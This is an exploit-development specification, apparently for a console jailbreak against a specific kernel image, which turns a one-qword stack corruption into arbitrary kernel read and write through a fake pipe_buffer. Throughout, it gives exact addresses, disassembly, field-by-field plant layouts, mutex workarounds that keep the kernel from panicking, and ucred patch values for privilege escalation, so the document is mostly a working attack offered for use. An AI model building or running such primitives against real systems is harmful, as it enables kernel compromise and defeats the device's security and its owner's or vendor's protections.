# Pipe fake-`pipe_buffer` → arbitrary kernel R/W — EXACT plant + readback spec

**Target:** `14.22/kernel.elf`, base `0xffffffff80210000`, `.text` delta 0 vs 14.00. READ-ONLY static RE.
**Live = static + SLIDE** (`running_base − 0x80210000`). All VAs below are static; add the boot slide for live.
**Scope:** validate the full fake-`pipe_buffer` → arb kernel READ (pipe_read copyout) and arb kernel WRITE
(pipe_write copyin) primitive reached by corrupting the FloodWrite cell (frame `0x36a8` = `_sleep`'s pushed
caller-`rbx` = the parked read pipe); give the exact plant byte-layout, copyout/copyin src/dst/len, the
survival proof, and the mutex requirement.

Functions (this image): `pipe_read = 0xffffffff80a10250`, `pipe_write = 0xffffffff80a10760`,
`uiomove = 0xffffffff809916b0`, `mtx_lock = 0xffffffff806cf8d0`, `mtx_unlock = 0xffffffff806cfe70`,
`_sleep = 0xffffffff80e322f0`, `pipelock/pipeunlock = 0xffffffff80e322f0/0xffffffff80e329b0`,
`KNOTE = 0xffffffff8051c460`.

---

## VERDICT (confidence: VERY HIGH on the primitive and survival; HIGH on the mutex plant)

> Corrupting the single qword at frame `0x36a8` (`rbx`→`fakeKVA`) and planting a fake `struct pipe` at
> `fakeKVA` turns the parked thread's `read()`/`write()` into a **full-width, controlled-address,
> repeatable arbitrary kernel READ (pipe_read copyout) and WRITE (pipe_write copyin)**.
> The sink dereferences `rbx` as **data only** — the thread's return address (`0x36d8`) and `pcb_rip`
> are **never** derived from the corrupted cell, so the thread `ret`s to `pipe_read`/`pipe_write` and
> back to userland normally. **No RIP control, no ROP, no IF=0 window → survival-safe.**
> The one non-obvious survival requirement: `fake+0xe8` (pipe_pair) **must equal the real parked
> rpipe KVA** (= the original value at `0x36a8`, GPU-readable before overwrite), so the post-wake
> `mtx_unlock`/`mtx_lock` around `uiomove` operate on the **same `pp_mtx` `_sleep` re-locked**.

---

## 0. `struct pipe` / `pipe_buffer` layout (recovered from pipe_read + pipe_write disasm)

`rbx` throughout both functions = `struct pipe *` (the read pipe for pipe_read, write pipe for pipe_write);
a `struct pipebuf` is embedded at `+0x00`. `sizeof(struct pipe) = 0x108` (two pipes + `pp_mtx` fit a
`pipepair` at `pair+0x210`, i.e. `0x108*2 = 0x210`).

| off | field | width | evidence (pipe_read unless noted) |
|----|----|----|----|
| `+0x00` | `pipe_buffer.cnt`  (bytes currently in buf) | u32 | `mov eax,[rbx]` cnt-gate @`0x80a103c8`; `sub [rbx],r13d` @`0x80a1044d` |
| `+0x04` | `pipe_buffer.in`   (write cursor) | u32 | `mov edi,[rbx+0x04]` @`0x80a10b24` (pipe_write); `mov qword[rbx+0x04],0` @`0x80a10456` |
| `+0x08` | `pipe_buffer.out`  (read cursor)  | u32 | `mov edi,[rbx+0x08]` @`0x80a10405` |
| `+0x0c` | `pipe_buffer.size` (buffer length)| u32 | `mov ecx,[rbx+0x0c]; sub ecx,[rbx+0x08]` = size−out @`0x80a103d2` |
| **`+0x10`** | **`pipe_buffer.buffer` (KVA)** | u64 | `add rdi,[rbx+0x10]` read @`0x80a10408`, write @`0x80a10b27` |
| `+0x18` | `pipe_buffer.object` (direct-write VM obj) | u64 | `mov rcx,[rbx+0x18]` @`0x80a10470`, gated by state `0x400` (DIRECTW) |
| `+0x58` | `pipe_sel` selinfo (si_note head …) | — | `lea rdi,[rbx+0x58]` @`0x80a106be` (only if state `0x40`) |
| `+0x68` | `pipe_sel.si_note` **knlist head** | u64 | `lea rdi,[rbx+0x68]; call KNOTE` @`0x80a10703` |
| `+0xa8` | pipelock wait channel | — | `lea rdi,[rbx+0xa8]; call wakeup` @`0x80a10671` |
| `+0xd8` | `pipe_sigio` | u64 | `cmp [rbx+0xd8],0` @`0x80a106e6` (only if state `0x04`) |
| `+0xe0` | peer pipe ptr | u64 | `mov rbx,[r15+0xe0]` @`0x80a10788` (pipe_write, DIRECTW-off) |
| `+0xe8` | **`pipe_pair`** (→ pipepair base; `pp_mtx` at `pair+0x210`, `mtx_lock` field at `pair+0x228`) | u64 | `add rdi,[rbx+0xe8]` then `mtx_lock(+0x228)` @`0x80a10268/0x80a10794`; `_sleep` lock arg = `[rbx+0xe8]+0x210` @`0x80a102c9/0x80a105a1` |
| `+0xf0` | `pipe_state` flags | u32 | `[rbx+0xf0]` tested `0x100`(LOCKFL)/`0x200`(LWANT)/`0x400`(DIRECTW)/`0x40`/`0x04`/`0x20` |
| `+0xf4` | busy/present counter | u32 | `inc [rbx+0xf4]` @`0x80a10283`; `dec [rbx+0xf4]` on every exit |

**Mutex geometry (critical for §4):** `[rbx+0xe8]` is the **pipe_pair pointer**, *not* the mutex. For the
read end `&pp_rpipe == pipepair base == rpipe`, so for a real read pipe `[rpipe+0xe8] == rpipe`
(self-referential). `pp_mtx` is a `struct mtx` at `pair+0x210`: its `lock_object` (passed to `_sleep`)
is at `pair+0x210`, its atomic `mtx_lock` field (the `cmpxchg` target in `mtx_lock`/`mtx_unlock`) is at
`pair+0x228` (`lock_object` is `0x18` bytes; `0x228−0x210 = 0x18`). Proof: entry lock
`mov edi,0x228; add rdi,[rbx+0xe8]; call 0x806cf8d0` and `0x806cf8d0` does
`cmp [rdi],0x04(MTX_UNOWNED); … lock cmpxchg [rdi],curthread` — a `mtx_lock` on `pair+0x228`.

---

## 1. Arbitrary READ — pipe_read copyout (0x80a10250)

Post-wake data path (empty-pipe reader woken by the peer `write()`), `rbx = fakeKVA`, uncorrupted reload:

```
0x80a103c8  mov  eax,[rbx]            ; cnt   (gate: cnt!=0 → take copyout branch, else socket/DIRECTW path)
0x80a103d2  mov  ecx,[rbx+0x0c]       ; size
0x80a103d5  sub  ecx,[rbx+0x08]       ; ecx = size - out  (contiguous bytes to end)
0x80a103e2  cmp  ecx,eax              ; …
0x80a103e4  cmovnb ecx,eax            ; ecx = min(size-out, cnt)
0x80a103ea  cmp  r15,r13 / cmovl      ; r13 = min(ecx, uio_resid)  ← final copy length
0x80a103d8  mov  rdi,[rbx+0xe8]       ; (unlock pp_mtx around uiomove)
0x80a103fd  add  rdi,0x228 / call 0x806cfe70   ; mtx_unlock([rbx+0xe8]+0x228)
0x80a10405  mov  edi,[rbx+0x08]       ; out
0x80a10408  add  rdi,[rbx+0x10]       ; SRC = buffer + out
0x80a1040c  mov  rdx,[uio]            ; uio (direction = copyout)
0x80a10410  mov  esi,r13d             ; LEN = min(size-out, cnt, uio_resid)
0x80a10413  call 0x809916b0           ; uiomove → copyout SRC..SRC+LEN → userland read() buffer
0x80a10428  add  rdi,0x228 / call 0x806cf8d0   ; mtx_lock (re-acquire pp_mtx)
0x80a1043c  … out += LEN; if out>=size out=0
0x80a1044d  sub  [rbx],r13d           ; cnt -= LEN
```

**Gating fields:** `cnt(+0x00)` must be ≠0 to enter copyout (`jz 0x80a10470` otherwise);
length = `min(size−out, cnt, uio_resid)`. `size` ≥ `0x4001` would divert to the direct-copy optimisation
(`cmp [rbx+0x0c],0x4001; jb skip` @`0x80a10330`) — **use `size=0x4000` to stay on the normal copyout path**
and keep the DIRECTW `+0x18` object field irrelevant.

### ARB-READ fake `pipe_buffer` (read N bytes from kernel KVA `A`)

| field | off | value |
|----|----|----|
| cnt | +0x00 | `N` (or ≥N; copyout length is `min(size,cnt,N_user)`) |
| in  | +0x04 | `0` |
| out | +0x08 | `0` |
| size| +0x0c | `0x4000` (≥ N, and < 0x4001 to avoid direct path) |
| buffer | +0x10 | **`A` = target kernel KVA** |
| pipe_pair | +0xe8 | **real rpipe KVA** (orig `0x36a8`; see §4) |
| state | +0xf0 | `0` |
| busy | +0xf4 | `1` |
| everything else (0x18, 0x58-0x68, 0xa8, 0xd8) | — | `0` |

Userland: `read(rfd, ubuf, N)` → `ubuf[0..N) = *(A..A+N)`. With `out=0, cnt=N, size=0x4000, resid=N`,
copyout length = `min(0x4000, N, N) = N`.

---

## 2. Arbitrary WRITE — pipe_write copyin (0x80a10760)

Post-wake (pipe-full writer woken by the peer `read()`), `rbx = fakeKVA`. Contiguous copyin segment:

```
0x80a10abb  mov  r14d,[rbx+0x0c]      ; size
0x80a10ac7  sub  ecx,[rbx]            ; free = size - cnt
0x80a10b08  sub  r14d,[rbx+0x04]      ; r14 = size - in  (contiguous room to end)
0x80a10b0f  cmp  r14d,r15d / cmovl r12d,r14d  ; r12 = min(desired, size-in)  ← this-seg length
0x80a10b16  add  rdi,0x228 / call 0x806cfe70  ; mtx_unlock([rbx+0xe8]+0x228) around uiomove
0x80a10b24  mov  edi,[rbx+0x04]       ; in
0x80a10b27  add  rdi,[rbx+0x10]       ; DST = buffer + in
0x80a10b2b  mov  esi,r12d             ; LEN  (this seg)
0x80a10b2e  mov  rdx,r13              ; uio (direction = copyin)
0x80a10b31  call 0x809916b0           ; uiomove → copyin userland write() buffer → DST..DST+LEN
0x80a10b4b  add  rdi,0x228 / call 0x806cf8d0  ; mtx_lock (re-acquire)
0x80a10bb0  … in += LEN; if in>=size in-=size ; 0x80a10bc7 cnt += LEN
```

(A second `uiomove` @`0x80a10b8d` handles the `out`-wrap tail; with `in=0, cnt=0` the whole write is one
contiguous segment and never wraps.) `desired = min(size−cnt, uio_resid)`; with `cnt=0, in=0, size=0x4000`
the free room is the whole buffer, so `LEN = min(0x4000, N)`.

Confirmed: the copyin writes the user's `write()` bytes to `pipe_buffer.buffer + in` = our target KVA.

### ARB-WRITE fake `pipe_buffer` (write N controlled bytes to kernel KVA `A`)

| field | off | value |
|----|----|----|
| cnt | +0x00 | `0` (buffer empty → full `size` free) |
| in  | +0x04 | `0` |
| out | +0x08 | `0` |
| size| +0x0c | `0x4000` (≥ N; keep < 0x8000 to avoid the `>0x4000`/SMALL-write fast toggles) |
| buffer | +0x10 | **`A` = target kernel KVA** |
| pipe_pair | +0xe8 | **real wpipe's pipe_pair** (see §4 note for the write park) |
| state | +0xf0 | `0` (no DIRECTW `0x400`) |
| busy | +0xf4 | `1` |
| everything else | — | `0` |

Userland: `write(wfd, src, N)` → `*(A..A+N) = src[0..N)`. For a credential patch N is ≤ `0x40`
(e.g. `ucred+0x04=0`, `+0x08=0`, `+0x58=0x4800000000000010`, `+0x60/+0x68=~0`), well under any wake-threshold.

---

## 3. SURVIVAL-SAFE: `rbx` is a data pointer only; `ret` uses an uncorrupted slot

`_sleep` epilogue (`0xffffffff80e3265b`):

```
0x80e3265b  add  rsp,0x58
0x80e3265f  pop  rbx        ; rbx ← [0x36a8]  = OUR CORRUPTED CELL → rbx = fakeKVA
0x80e32660  pop  r12        ; ← 0x36b0
0x80e32662  pop  r13        ; ← 0x36b8
0x80e32664  pop  r14        ; ← 0x36c0
0x80e32666  pop  r15        ; ← 0x36c8
0x80e32668  pop  rbp        ; ← 0x36d0
0x80e32669  ret             ; ← [0x36d8] = saved RA = 0x80a102df  (UNCORRUPTED)
```

- We corrupt exactly **one** qword, `0x36a8` (`rbx`). The return address lives at a **different** slot,
  `0x36d8` (`= R0`, `_sleep` entry rsp), and is **not touched**. `ret` transfers to `pipe_read`'s
  msleep-return `0x80a102df` — the normal in-function continuation.
- `rbx` is thereafter used **only** as a data base: `[rbx]`, `[rbx+0x08]`, `[rbx+0x10]` (copyout src),
  `[rbx+0x04]+[rbx+0x10]` (copyin dst), `[rbx+0xe8]+0x228` (mtx). No instruction loads a code pointer
  from `rbx` or any `pipe_buffer` cell; `uiomove`/`mtx_*` are reached by **direct `call`** to fixed
  `.text` VAs, not through the struct.
- `pcb_rip` is irrelevant: the resume restores `rip` from the scheduler's saved context
  (`mi_switch`/`cpu_switch`), which lands back inside `_sleep`, which then `ret`s via `0x36d8`. The
  corrupted cell participates in the register-restore of `rbx` alone.
- After copyout/copyin the thread completes `pipe_read`/`pipe_write` (counter cleanup, unlock) and returns
  up to `sys_read`/`sys_write` → userland. **No clean-resume gadgetry, no `IF=0` window, no ROP.**

This is the structural reason FloodWrite is survival-safe where cap-62 clean-resume is not: the woken
thread never leaves the kernel's own control flow.

---

## 4. On-frame `pp_mtx` requirement — no deadlock / no corruption

Both copy paths **unlock then re-lock** `pp_mtx` around `uiomove`, addressed as `[rbx+0xe8]+0x228`
(read: `0x80a103d8`/`0x80a10428`; write: `0x80a10b16`/`0x80a10b4b`). After waking, `_sleep` has already
**re-locked the REAL `pp_mtx`** before returning: `_sleep` was called with the lock arg
`rsi = [real_rpipe+0xe8] + 0x210` (@`0x80a102c9`/`0x80a105a1`), saved it in its own frame
(`[rbp−0x58] = 0x3678`), and re-acquires that exact `lock_object` on wake. `mtx_unlock` (`0x806cfe70`)
asserts `[mtx] == curthread`; if the post-wake `[fake+0xe8]+0x228` is **not** that same real `mtx_lock`
field, the unlock hits the slow path / "mutex not owned" → panic.

**Therefore `fake+0xe8` MUST point at the real parked pipe's pipepair base** so that:
- `[fake+0xe8]+0x228` = real `pp_mtx.mtx_lock` (the field `_sleep` relocked; owner = curthread → clean
  unlock → `uiomove` → clean relock), and
- `[fake+0xe8]+0x210` = real `pp_mtx` base (consistent if any further `_sleep` runs).

For the **read** park the pipepair base **is the real rpipe itself** (`[rpipe+0xe8] == rpipe`,
self-referential, read end = pair base). So the exact, self-validating plant is:

> **`fake+0xe8` = the original qword at frame `0x36a8`** — the real `rpipe` KVA, which the probe
> **GPU-reads before overwriting it**. No separate leak is needed.

Cross-check with the on-hardware dump (`finding-rbxchain-exact.md`): frame `0x3678` ("pipeA") =
`_sleep`'s lock arg = `rpipe+0x210`; frame `0x36a8`/`0x3690` ("pipeB") = `rpipe`. Relation
`[0x3678] = [0x36a8] + 0x210` confirms the geometry; planting `fake+0xe8 = [0x36a8]` makes
`[fake+0xe8]+0x210 = [0x3678]` and `[fake+0xe8]+0x228 = [0x3678]+0x18` = the real locked `mtx_lock`.
Alternative form if only `0x3678` is read: **`fake+0xe8 = [0x3678] − 0x210`**.

> **Write-park note:** `pipe_write` parks in a *different* `_sleep` call-site (different `rsp` depth:
> `pipe_write` does `sub rsp,0x38` vs `pipe_read`'s `0x28`), so the write-parked `rbx` sits at a
> different absolute frame offset than `0x36a8` and must be pinned separately (same `R0−0x30` rule off
> `pipe_write`'s msleep rsp). For the write end `wpipe = pair+0x108`, so `[wpipe+0xe8] = pair = wpipe−0x108`;
> set `fake+0xe8 = [write_cell] − 0x108` (= real pipepair base), or simplest: GPU-read `[wpipe+0xe8]`
> from the frame and copy it verbatim. Credential patching only needs the **write** once, so pin the
> write park when wiring the WRITEPATH branch; the **read** park (`0x36a8`) is fully specified here.

### No stray wakeups touch bad pointers
After the copy, `pipe_read` runs its "woke writers?" block only if `size − cnt ≥ 0x200`
(`0x80a106ad cmp eax,0x200; jb 0x80a10713`). Keep per-call length `N < 0x200` (trivially true for cred
writes/small reads) → `size−cnt' < 0x200` → the **entire** `pipeselwakeup`/`pgsigio`/`KNOTE` block is
skipped and the thread goes straight to the final `mtx_unlock` + return. For larger bulk reads where the
block runs: it is still safe with the zeroed fake — `selwakeup`(`0x40`) and `pgsigio`(`0x04`) are
state-gated (both clear in `fake+0xf0`), and `KNOTE` is called as `KNOTE([rbx+0x68], 0, 1)`
(`0x80a10707 mov edx,1`). `KNOTE` (`0x8051c460`) with `flags&1` **skips the `call [list+0x08]` lock fptr**
(`0x8051c485 jnz 0x8051c4b1`) and, with `[fake+0x68] = 0`, hits `test rdi,rdi; jz` at `0x8051c478` and
returns immediately — **no fptr deref, no list walk.** Zeroing the fake struct makes this automatic.

---

## 5. Deliverable summary

**Corrupt:** one qword, frame `0x36a8` ← `fakeKVA` (`= pageBase+0x1000`, the GPU-stale-PTE frame).

**Plant at `fakeKVA` (zero the full 0x108, then set):**

| purpose | off | ARB-READ | ARB-WRITE |
|----|----|----|----|
| cnt | +0x00 | `N` | `0` |
| in | +0x04 | `0` | `0` |
| out | +0x08 | `0` | `0` |
| size | +0x0c | `0x4000` | `0x4000` |
| **buffer (target KVA)** | +0x10 | `A` | `A` |
| **pipe_pair (= real pipe KVA)** | +0xe8 | `[0x36a8]` (orig rpipe) | `[write_cell]−0x108` (orig pipepair) |
| state flags | +0xf0 | `0` | `0` |
| busy | +0xf4 | `1` | `1` |
| si_note / selinfo / sigio / object | +0x18,0x58,0x68,0xd8 | `0` | `0` |

**Copyout (READ):** SRC `= [rbx+0x10] + [rbx+0x08]` = `A + 0`; LEN `= min(size−out, cnt, uio_resid) = N`;
`uiomove` @`0x80a10413` → userland `read(rfd, ubuf, N)` buffer. **Kernel source = `A`; userland
destination = the `read()` ubuf** (in the probe, the PCBLAND park buffer `park+0x340 rdbuf`).

**Copyin (WRITE):** DST `= [rbx+0x10] + [rbx+0x04]` = `A + 0`; LEN `= min(size−cnt, uio_resid) = N`;
`uiomove` @`0x80a10b31` ← userland `write(wfd, src, N)` buffer. **Userland source = the `write()` src;
kernel destination = `A`.**

**Survival:** `ret` uses uncorrupted `0x36d8` (= `0x80a102df`); `rbx` is data-only; `fake+0xe8 = real
pipe KVA` keeps every `mtx_unlock`/`mtx_lock` on the real `pp_mtx` `_sleep` relocked; `fake+0x68=0` and
state=0 make all wakeup paths no-ops. Repeatable: re-plant `buffer`/`cnt`/`in`/`out` per operation and
re-fire `read()`/`write()`.

## Caveats
- `fake+0xe8` is the single survival-critical plant; derive it from the frame itself (GPU-read `0x36a8`
  pre-overwrite) — do **not** use a stale/assumed value, or the first post-wake `mtx_unlock` panics.
- READ `size=0x4000` (not ≥`0x4001`) avoids the direct-copy diversion; DIRECTW (`0xf0 & 0x400`) must stay
  clear on both paths.
- GPU-DMA non-coherence (shared with all FloodWrite plants): write the fake from a cold/early spray wave
  and GPU-read-confirm the frame before firing, so the CPU re-fetches the planted cells from RAM.
- The **write** park's frame offset is not pinned here (pin it when wiring WRITEPATH; same `_sleep`
  `R0−0x30` rule at `pipe_write`'s msleep rsp). The **read** primitive is fully specified and matches the
  live-anchored `0x36a8` cell in `finding-rbxchain-exact.md`.
